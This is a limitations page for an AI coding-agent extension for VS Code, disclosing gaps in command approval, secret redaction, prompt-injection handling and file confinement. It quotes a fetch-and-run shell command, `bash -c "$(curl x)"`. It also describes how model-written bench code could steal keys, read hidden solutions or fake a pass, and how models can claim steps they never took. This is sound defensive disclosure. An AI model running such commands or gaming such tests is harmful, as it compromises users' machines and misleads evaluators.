# Known limitations

What Karigar does **not** protect against, as found by the security checklist run (T28d), and where it stops under rough conditions and what it costs in speed and memory (T30b and T30c, at the end). Smaller feature limits are in `docs/REVIEW_NOTES.md`. Re-read this page before every release.

## Before the first release (owner decisions)
- **No conduct contact yet** in `CODE_OF_CONDUCT.md` (a placeholder).
- **No real reporting contact yet.** `SECURITY.md` describes the private process but its contact is a placeholder. Fill it in or turn on GitHub private vulnerability reporting. The 7-day and 30-day promises in that file also need your agreement. This is why that checklist box is not ticked.
- **The README's links point at `https://github.com/TahaKotwal12/karigar`** once packaged. They work only after that repository is public and the code is pushed.
- **Another extension is called KARIGAR** on Open VSX (a code audit tool by a different author). The full ids differ, but people may mix the two up. The owner chose to keep the name (T34).
- `@testing-library/dom` and `@vitest/coverage-v8` are not on the dependency allow-list; `@vscode/vsce-sign` has a Microsoft license. All are development-only (`docs/DEPENDENCIES.md`).

## Chat
- **The offer to switch from Ask to Act is a guess from the first words** (English, and a few Hindi ones). It can miss a request, or ask when you only wanted an answer.
- **In a chat, a written reply ends the turn.** A model can say it did something it did not do: check the tool lines and your files. Karigar points out a few cases (cut off, a promised step, printed code), not all. A reply the provider ends early for its own reasons is not marked.
- **The context meter** shows the size of the last request and reply. When the model's size is unknown it says "size assumed" and uses 32k; a local server may really give less. A reopened chat shows no meter until its next reply, and after being shortened on disk may show fewer tokens than were used.

## Commands
- **The command policy is not a sandbox.** An approved command runs with your own rights and can do anything you can. Read it before you approve it.
- Some download-and-run forms are asked about instead of refused (for example `bash -o pipefail -c "$(curl x)"`). You still see them before they run.
- A check such as `npm test` runs whatever the project says it runs. An approved command that changes `package.json` can change what a later `npm test` does without a new question.

## Secrets
- **What goes to your model is not scrubbed.** File content (read or searched) and the messages you type are sent as they are, even when they contain an obvious key. This is on purpose for files (a blacked-out file could be written back damaged), but it means: do not let Karigar read a file with a key in it unless you accept that your provider sees it.
- **Only `.env`-style files ask before they are read.** Other secret files (`id_rsa`, `*.pem`, `*.key`, `credentials`, `secrets.json`) are read without a question, and are also copied into the checkpoint storage on your computer. Add them to `.karigarignore` to keep Karigar away from them.
- What Karigar **does** hide (key-shaped text, plus the keys you saved in it): the chat screen, saved chats, saved pipeline runs and reports, and logs. Command output is cleaned before it reaches the model (key shapes and the values of secret environment variables, not your saved keys).
- **Some keys cannot be recognised by shape**: Mistral, Azure OpenAI, custom servers and older Together keys. They are hidden only if you saved that exact key in Karigar, and not in command output or the "Karigar Commands" output panel.
- Redaction is best effort: a password that looks like code (`password=abc()`) is kept, a key can show for a moment while a reply is still arriving, and a secret split across two streamed pieces can reach a saved transcript in rare cases.
- **Read the debug bundle before you share it.** It leaves out chat messages, warnings and file contents, but your test command (which a model may have suggested), model names, provider ids and server names are in it and can name files, folders or private servers. A key is hidden only if it has a known shape or is saved in Karigar. Hiding the user name is a best effort: a nickname, a shortened name outside the user folder, or a name of one or two letters can stay. The log lines come from the whole time VS Code has been open, not only the open folder, and the last pipeline run may be from another folder.
- **Approval cards show exactly what will happen**, so a secret in a command or diff is visible on the card. Only the keys you saved in Karigar are masked there.
- **If you edit a plan or a task that holds something that looks like a secret**, the blacked-out words shown on screen are what gets saved. Approving without edits keeps the original.
- **The live Pipeline screen can show a key that arrives in pieces**, and keeps showing it until the screen is reloaded. Each piece is checked on its own there. The Chat screen checks the whole reply.
- A resumed chat or pipeline run sees `[redacted]` where something was hidden, which can also be ordinary wording that looked like a secret. A test command that holds a secret is not saved with the run, so after a resume Karigar looks for it again or asks while tasks are still to be done. A run interrupted during its final check skips that check instead, and is never reported as VERIFIED.
- The history scan (`npm run scan:secrets`) is weaker than redaction: it finds known key shapes, private-key headers and long quoted values. It misses unquoted `NAME=value`, headers, passwords inside web addresses, short passwords, UTF-16 files and tag messages. It is run by hand, not in CI.

## Prompt injection
- A tool call quoted outside a code block as the very last thing in a reply looks like a real one. Policy and approval still apply to it.
- When a long chat is shortened, the model-written summary is added as plain labelled text, not inside an "untrusted data" block, and has no scenario test.
- Project rules files that are symbolic links rely on the folder check and have no test of their own.
- The scenario tests use a scripted model that obeys every hostile instruction. They show what the code allows, not how a real model behaves.

## Files
- The folder check looks at a path and then opens it. A program that swaps a folder for a link in between is not caught.
- Reading ordinary files never asks (see "Secrets" for which files do).

## Bench (developer tool, not part of the extension)
- With a real model, the bench runs the code that model wrote on your computer, as you, with no sandbox (`bench/README.md`). That code could read your bench API key (use a throwaway free-tier key), read the hidden tests and solutions, or fake a pass. A process it leaves running can change files while the score is taken.

## Supply chain
- `npm audit` shows moderate findings in development-only packages inside the packaging tool (`docs/DEPENDENCIES.md`). Shipped code has none.
- Some development packages run install scripts during `npm ci` (`esbuild`, `keytar`, `@vscode/vsce-sign`, `fsevents`). Our own `package.json` has none.
- `ovsx`, used only to publish to Open VSX, is EPL-2.0 and its own dependencies are not locked.

## Not yet verified
- The extension itself has not been tried by hand with a real provider (T35). The bench ran the same engine with OpenRouter and Ollama models in Act mode only; Pipeline mode has never run with a real model.
- The webview's content security policy and cleaning are tested on the page text and in a simulated browser. Inside a real VS Code the tests only check that the page starts (T30a).

## Pictures and documents
- Only the words of a document are read: not its pictures, colours or layout. A scanned PDF has no words; attach a screenshot instead. Some PDFs in Chinese, Japanese or Korean may read wrongly.
- Changing a Word, Excel or PDF file means making it again from words, so its old formatting is lost. The approval card says so, and a restore point is taken first.
- A new PDF can hold only Western letters; others (Hindi, for example) become "?". A Word file keeps them.
- The words of an attached file are sent to your model as they are. Keys are hidden in saved chats, not in what is sent, so do not attach a file with passwords.
- The microphone button is Windows voice typing: Windows only, it needs the internet and sends your voice to Microsoft, not to your AI provider.
- Pipeline mode has no paperclip; it can read documents that are in the project.
- The documents Karigar makes have not been checked in Microsoft Office by the automated tests.

## Big projects
- Find by name and file outline are only as good as the installed language extension. When it does not know a name, Karigar loads one source file each for TypeScript/JavaScript, Java, C/C++, Python, C#, Go, Rust, Kotlin, PHP, Ruby and Swift to wake it and asks again, then falls back to text search. Other languages are not woken. In a very large project, looking up an unknown name may wait up to 5 seconds for this search each time. A large Java or C++ project can still be indexing at that point, and in a TypeScript repository with several `tsconfig.json` files only the parts already loaded are searched.
- The project overview stops counting at 50,000 files; look inside one folder for detail. Build output in `out` or `target` counts toward that number unless your ignore files list it.
- Only the first workspace folder is used.
- Above 20,000 files or 500 MB (or without git), Undo in Act mode covers only the files Karigar edited itself, from copies kept in memory (up to 300 MB, then the oldest are dropped and that reply has no Undo; all are lost when the window reloads). Changes made by commands or plug-ins are not reverted, and after a reply that only ran commands or plug-ins, no Undo is offered. Pipeline has no restore point there.
- The "Used by other code" list on a file-change card is only as good as the installed language extension. It covers named functions, classes and methods in files that already exist, in Act mode only (not Pipeline), and waits up to five seconds. If VS Code does not answer, the card says so; it never says "no uses" then. In languages where a function ends at its last indented line (Python), a statement added at the very end of a function is not noticed. If the file has unsaved changes in the editor, or VS Code was too slow a moment ago, the card says it cannot tell, even for a change that touches no named thing. With more than 200 uses only the first 200 are checked, so the count is a minimum.
- Pipeline mode does not have these tools yet.
- Not measured on a very large real project.

## The editor
- VS Code often reports problems only for files that are open, so "no errors" does not prove there are none.
- Pipeline mode does not read the Problems panel; it runs your tests.

## Plug-in (MCP) servers
- Act mode only. Pipeline does not use them. New servers apply to new chats; turning off, removing or re-keying one cuts it off in open chats too.
- A server that forgets the connection is reached again only from a new chat.
- A call with a value that only looks like a secret (some "page token" values) is refused too.
- On the approval card, your saved AI-provider keys are always shown masked, even inside a plug-in call.
- Only tools are used (not a server's "resources" or "prompts"). Sign-in through a browser (OAuth) is not supported: a server needs no key or a key you can paste. Figma's online server is therefore not offered.
- The ready-made entries were written from each service's public pages and **have not been tried against the real services**. Checkmarx's documentation pages could not be opened, so you paste its address yourself.
- "Restore" cannot undo what a server did outside your project folder or on a website.
- Restore points are taken before a call, but a server program can keep running and change files later.

## Things users may expect that do not work yet
- **"Undo last changes" covers only the newest reply that changed files**, in the chat you are in. It is gone after **New chat**, opening an older chat or a reload. It puts the whole folder back (in very big projects only the files Karigar edited, see above), including your own edits and any Pipeline changes made since, and it does not cover files that restore points leave out (see above). The model is not told about the undo. A reply that changed only files restore points leave out does not move the point, so Undo then reverts the changes before it.
- **Pipeline restore points can be used only for the run on screen**, until VS Code is reloaded.
- **There is no "ask before every read" option.** Ordinary reads never ask.
- **"Retries per task" counts every try**, so 0 and 1 both mean one try.
- **A pipeline run does not carry on by itself after a reload.** It is paused and can be resumed with **Resume**; the step that was running starts again from its beginning, and a run waiting for **Accept** runs the final check again.
- **Token and money limits start again from zero when a run is resumed.**
- **A `model:` line in a role file is ignored**, and so is the whole of `.karigar/agents/planner.md`.
- **`/stop` stops the chat only.** Use **Stop run** or `Karigar: Stop` for a pipeline run.
- The scripted **pipeline** demo exists only in the development window (F5). The demo for an installed copy shows Act mode.

## What the documentation could not check (T32)
Tests check that the commands, settings, links, provider addresses, limits and file names in the documents match the code. Checked once by hand (a script, not a test): the `.vsix` builds, installs into a fresh profile of VS Code 1.146.0 on Windows, activates, offers the eight commands the README lists and opens its chat and settings page. These were **not** checked:
- **Other companies' steps and facts**: creating keys, installing Ollama or LM Studio, `ollama pull`, free tiers, model names, web addresses of key pages. The presets were read from their documentation on 2026-12-08.
- **The clicks inside VS Code** in the README (installing from a `.vsix` through the menu, the demo, the welcome card with a real provider): read from the code and tested with stand-ins, not clicked through by a person.
- **Installing from the command line** was tried only on Windows with the oldest supported VS Code. Not on macOS or Linux; the Mac key shortcuts are VS Code's usual ones.
- **Building from source** was not tried from a fresh copy of the project.
- **How things look**: the Mermaid diagram on GitHub, and every screen. There are no screenshots yet (`docs/SCREENSHOTS.md`).

## GitHub files not yet tried (T33)
- **Publishing to the VS Code Marketplace with `VSCE_PAT` may already not work**: Microsoft is retiring that kind of token (see the warning in `docs/RELEASE_GUIDE.md`).
- **Neither workflow has run on GitHub.** The tests check their safety rules and they parse as YAML; the whole project has never been tested on Linux.
- The **release and publish steps** cannot be tried without a tag and real tokens. The options given to `vsce` were read from its code, those of `ovsx`, `gh` and the actions from their published pages.
- The menu names in `docs/GITHUB_SETUP.md` were written from knowledge of GitHub, not checked against the live pages.
- `CODE_OF_CONDUCT.md` is the Contributor Covenant 2.1 typed from knowledge, not compared with the official page.
- The issue forms and `dependabot.yml` are only checked as YAML, not by GitHub.

## Rough conditions (T30b)
Tests are in `test/unit/` unless another place is named.

| Condition | What Karigar does | What it does not do | Tests |
|---|---|---|---|
| Huge project (100,000 files) | `list_files` shows 500 entries; `search_files` stops after 20,000 files or 10 seconds and says so; checkpoints turn themselves off above 20,000 files or 500 MB and say so | Without checkpoints there is no "restore". The 500 MB limit measures everything only for the first checkpoint; later ones count what is new or changed. `@` file suggestions only know the first 5,000 entries. The test-tamper check looks at 20,000 files and 3,000 test files and warns that it is incomplete. A folder is listed whole in memory before it is cut. Not timed on a real disk | `robustness/bigProject`, `checkpoints/shadowGit` |
| Giant files | Not read above 10 MB, not searched above 2 MB, not changed above 10 MB; one read gives at most 2,000 lines or 100 KB | A bigger file cannot be read even in part | `robustness/files`, `tools/readFile`, `tools/listAndSearch` |
| Binary files | Not read, searched or changed | "Binary" means a zero byte in the first 1 MB; other non-text formats may be read as garbled text (they are never saved back unless they are valid UTF-8) | `robustness/files`, `tools/readFile`, `agent/rulesAndMentions` |
| Very long lines | Reads cut them at 100 KB, search shows 300 letters per line, a slow pattern is stopped | A line longer than 100 KB cannot be seen past that point | `robustness/files`, `tools/hostile` |
| Extremely long model output | A reply over 4 million letters, or a stream over 128 MB, is stopped, not retried and not kept in the history; a summary of old steps is cut at 20,000 letters | Text already shown stays on screen, and a very long chat reply makes the screen slow and updates in bigger steps. A provider's hidden thinking data counts only toward the 128 MB. A reply stopped by the 128 MB limit before showing any words is not counted toward your budget. A model list or other non-streamed answer has no size limit | `robustness/longReply`, `robustness/network` |
| Connection drops mid-reply | Before any words arrive, up to 3 more tries; once words have arrived, the half reply is thrown away and asked for again, 2 more times at most. If it still fails, the last half reply's words are kept | Each try is paid for; tries that showed no words are not counted toward your budget | `robustness/network`, `agent/loopGuards`, `contract/` |
| Provider sends invalid JSON | A plain "cut off or unreadable" message, with the same retries as a dropped connection | | `robustness/network` |
| VS Code crashes or reloads mid-run | After a crash a pipeline run can be resumed from its last saved step (also after a normal close or reload); a chat you open again from the history list warns that a step may be half done | A step that was running starts again from its beginning. Not tested with a real reload inside VS Code | `pipeline/orchestratorResume`, `host/history` |
| Several folders in one workspace | Karigar uses the first and warns | It cannot work across folders or let you pick another | `host/folders` |
| Windows paths | Backslashes work, CRLF line endings are kept; other drives, network paths, device names, short (8.3) names and `file:stream` forms are refused | Paths over 260 letters are not tested. CI runs on Linux, so Windows behaviour is simulated there | `robustness/files`, `safety/confinement`, `tools/commandReview` |

## Performance (T30c)
`npm run perf` measures these and fails when a budget is broken; CI runs it. The numbers are from the owner's Windows PC on 2026-12-10 and will differ on yours.

| Budget | Limit | Measured | What the number does not cover |
|---|---|---|---|
| Load and activate the extension (plain Node, pretend VS Code) | 200 ms | about 50 ms | VS Code's own work (next row) |
| Size of the extension's script | 900 KB | 787 KB | |
| Size of the screen's script | 600 KB | 492 KB | |
| Script start to a usable chat (simulated browser) | 500 ms | 50 to 100 ms | A real browser's styling and painting, and VS Code creating the panel. "Loading Karigar…" shows until the script has run |
| Drawing a restored chat of 600 short rows (simulated browser) | 3 s | 75 to 160 ms | The same; long replies and big code blocks take longer |
| Memory per message while a chat is open (extension side) | 50 KB | 9 KB | The screen's own memory is not measured |
| Left over after closing a 200-message chat | 10 MB | 1 MB | Replies in the test are about 2 KB, with no file reads or commands |
| Added by a second 200-message chat | 3 MB | nothing | |
| Parts of a closed chat still in memory (its agent, its rows) | none | none | Only these parts are tagged; a leak of something else shows up only if it is bigger than the two budgets above |

**Activation inside a real VS Code can take longer than 200 ms.** The integration test measured 107 to 266 ms for the first activation, taken while VS Code itself was still starting. A one-off temporary timer (no script repeats it) showed Karigar's share to be about 25 to 40 ms (loading 24 to 33 ms, `activate` 2 to 4 ms); the rest is VS Code's own work. Because Karigar's share is small, nothing is loaded lazily. The integration test only fails above 2 seconds.

- A chat that stays open keeps all its rows on screen and in memory; a very long one may get slower to scroll. Start a new chat to free it.
